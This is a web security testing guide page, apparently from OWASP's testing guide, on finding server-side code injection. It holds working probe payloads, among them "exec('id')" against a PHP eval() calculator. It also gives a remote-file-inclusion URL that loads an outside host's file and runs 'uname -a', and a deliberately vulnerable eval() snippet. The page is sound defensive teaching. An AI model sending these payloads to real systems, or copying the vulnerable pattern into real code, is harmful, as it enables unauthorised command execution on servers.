# Code Injection

|ID          |
|------------|
|WSTG-INJT-05|

## Summary

This section describes how a tester can check if it is possible to enter code as input on a web page and have it executed by the web server.

In [Code Injection](https://owasp.org/www-community/attacks/Code_Injection) testing, a tester submits input that is processed by the web server as dynamic code or as an included file. These tests can target any server-side language that can evaluate a string as code, such as PHP, Python, or JavaScript. Proper input validation and secure coding practices need to be employed to protect against these attacks.

## Test Objectives

- Identify injection points where you can inject code into the application.
- Assess the injection severity.

## How to Test

### Black-Box Testing

#### Evaluated Input

Look for parameters whose values look like expressions, templates, filters, or calculations, and send a value that changes when it is evaluated. If the application returns the result of the expression instead of the text that was sent, the input is being run as code. A follow-up value that calls a function confirms it, and an incomplete expression often causes a parse error.

For example, a calculator page passes the `expr` parameter to PHP's `eval()`. Sending these values to `https://www.example.com/calc.php?expr=` (URL-encoded) gives the following responses:

|Value of `expr`|Response|
|---------------|--------|
|`7*6`|`Result: 42`|
|`phpversion()`|`Result: 8.3.6`|
|`exec('id')`|`Result: uid=33(www-data) gid=33(www-data) groups=33(www-data)`|
|`7*`|`500 Internal Server Error`|

The first value shows that the input is evaluated, the second confirms that it runs as PHP, and the third shows that code injection gives operating system command execution as the web server user.

#### PHP Injection Vulnerabilities

Using the querystring, the tester can inject code (in this example, a malicious URL) to be processed as part of the included file:

`https://www.example.com/uptime.php?pin=https://www.example2.com/packx1/cs.jpg?&cmd=uname%20-a`

> The malicious URL is accepted as a parameter for the PHP page, which will later use the value in an included file.

### Gray-Box Testing

#### Code Evaluation Functions

Examine the code for user input that reaches a function that runs a string as code:

- PHP: `eval()`, and in older versions `assert()` with a string argument (removed in PHP 8.0), `create_function()` (removed in PHP 8.0), and `preg_replace()` with the `/e` modifier (removed in PHP 7.0)
- Python: `eval()` and `exec()` (and `compile()`, which only produces a code object that `exec()` or `eval()` then runs, so compilation alone is not execution)
- JavaScript and Node.js: `eval()`, `new Function()`, `setTimeout()` and `setInterval()` with a string argument, and the `vm` module
- Ruby: `eval()`, `instance_eval()`, and `class_eval()`
- Java: `ScriptEngine.eval()` and expression language evaluators

The calculator in the previous example builds its code from the request:

```php
<?php
$expr = $_GET['expr'] ?? '0';
eval('$result = ' . $expr . ';');
echo "Result: " . $result . "\n";
```

Any PHP code in `expr` runs with the privileges of the web server. Input that only needs to be calculated or filtered should be handled by a parser that accepts a fixed set of operations, never by passing it to an evaluation function.

### References

- [Insecure.org](https://insecure.org/)
- [Wikipedia](https://www.wikipedia.org)
- [OWASP Community - Code Injection](https://community.owasp.org/attacks/Code_Injection)
